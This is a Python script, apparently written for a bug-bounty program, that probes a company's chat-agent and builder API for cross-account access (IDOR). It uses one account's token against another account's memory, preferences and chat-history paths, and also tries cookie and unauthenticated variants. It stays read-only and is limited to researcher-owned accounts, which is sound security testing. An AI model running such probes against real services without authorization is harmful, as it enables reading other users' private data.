#!/usr/bin/env python3
"""chat-agent path-prefix IDOR battery + builder-api.corporatetools.com auth.
Researcher-owned accounts only. GET/OPTIONS only. Handle header everywhere.
Hypothesis: routes are /{account_id}/<resource>; middleware 401s before routing.
If b@ Bearer can read a@'s account_id paths => cross-account read (IDOR).
"""
import json, time
import requests

H1 = {"X-HackerOne-Handle": "xxssrf", "Accept": "application/json"}
CAIRO = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())

def load(path):
    d = json.load(open(path))
    return d["token"] if "token" in d else d

PT_B = load("/home/z/my-project/secrets/tokens/ct-portal-token-b.json")
PT_A = load("/home/z/my-project/secrets/tokens/ct-portal-token.json")
B_ID = "397376bc-6280-421f-b684-c1fd633d10b3"   # b@ (attacker session)
A_ID = "4cb02cb5-19b9-4251-96fd-977a9cd4deb6"   # a@ (target account)

s = requests.Session(); s.trust_env = True
CHAT = "https://chat-agent.corporatetools.com"
results = {"captured": CAIRO, "attacker": "b@tolvix.xyz bearer=CT portal JWT",
           "hypothesis": "routes prefixed by account_id; cross-account probe a@ via b@", "tests": []}

def probe(url, tag, bearer=PT_B, method="GET", cookies=None, timeout=15):
    h = dict(H1)
    if bearer: h["Authorization"] = "Bearer " + bearer
    try:
        if method == "GET":
            r = s.get(url, headers=h, cookies=cookies, timeout=timeout)
        else:
            r = s.request(method, url, headers=h, timeout=timeout)
        results["tests"].append({"test": tag, "method": method, "url": url,
                                 "status": r.status_code, "len": len(r.text),
                                 "allow": r.headers.get("allow", ""),
                                 "body": r.text[:300]})
        return r
    except Exception as e:
        results["tests"].append({"test": tag, "url": url, "error": str(e)[:160]})
        return None

# 1. controls: own-account paths (b@ on b@)
for p in ["/preferences", "/memory", "/chat/history", "/chat/stream"]:
    probe(f"{CHAT}/{B_ID}{p}", f"CTRL_b_own_{p.strip('/').replace('/','_')}")
    probe(f"{CHAT}/{B_ID}{p}", f"OPT_b_own_{p.strip('/').replace('/','_')}", method="OPTIONS")

# 2. cross-account: b@ bearer -> a@ account paths
for p in ["/preferences", "/memory", "/chat/history", "/chat/stream"]:
    probe(f"{CHAT}/{A_ID}{p}", f"IDOR_b_to_a_{p.strip('/').replace('/','_')}")

# 3. cookie-based auth variant (HttpOnly=false tokens on .onlineaccount.net)
ck = {"token": PT_B, "secure_token": PT_B}
probe(f"{CHAT}/{A_ID}/memory", "IDOR_cookieauth_b_to_a_memory", bearer=None, cookies=ck)
probe(f"{CHAT}/{B_ID}/memory", "CTRL_cookieauth_own", bearer=None, cookies=ck)

# 4. header-variant auth
probe(f"{CHAT}/{A_ID}/memory", "IDOR_xauthheader", bearer=None)  # just confirm 401 shape
probe(f"{CHAT}/{A_ID}/chat/history?limit=50", "IDOR_history_limit")

json.dump(results, open("runs/corporatetools/chat-agent-idor2.json", "w"), indent=1)

# 5. builder-api real host
bres = {"captured": CAIRO, "bearer": "ct portal JWT (b@)", "tests": []}
BH = "https://builder-api.corporatetools.com"
for p in ["/", "/openapi.json", "/docs", "/health", "/version", "/api/_bh", "/metrics"]:
    try:
        r = s.get(BH + p, headers={**H1, "Authorization": "Bearer " + PT_B}, timeout=15)
        bres["tests"].append({"path": p, "status": r.status_code, "len": len(r.text),
                              "ctype": r.headers.get("content-type", ""), "body": r.text[:300]})
    except Exception as e:
        bres["tests"].append({"path": p, "error": str(e)[:160]})
# no-auth control
try:
    r = s.get(BH + "/", headers=H1, timeout=15)
    bres["tests"].append({"path": "/", "auth": "none", "status": r.status_code,
                          "len": len(r.text), "body": r.text[:200]})
except Exception as e:
    bres["tests"].append({"path": "/", "auth": "none", "error": str(e)[:160]})
json.dump(bres, open("runs/corporatetools/builder-api-auth.json", "w"), indent=1)

print("== chat-agent ==")
for t in results["tests"]:
    if t.get("status"):
        print(f"{t['test']:34} {t['status']} allow={t.get('allow','')} len={t.get('len')} {t.get('body','')[:110]}".replace(chr(10),' '))
print("== builder-api ==")
for t in bres["tests"]:
    print(f"{t['path']:14} auth={t.get('auth','bearer')} {t.get('status', t.get('error','ERR')[:50])} len={t.get('len')} {t.get('body','')[:110]}".replace(chr(10),' '))
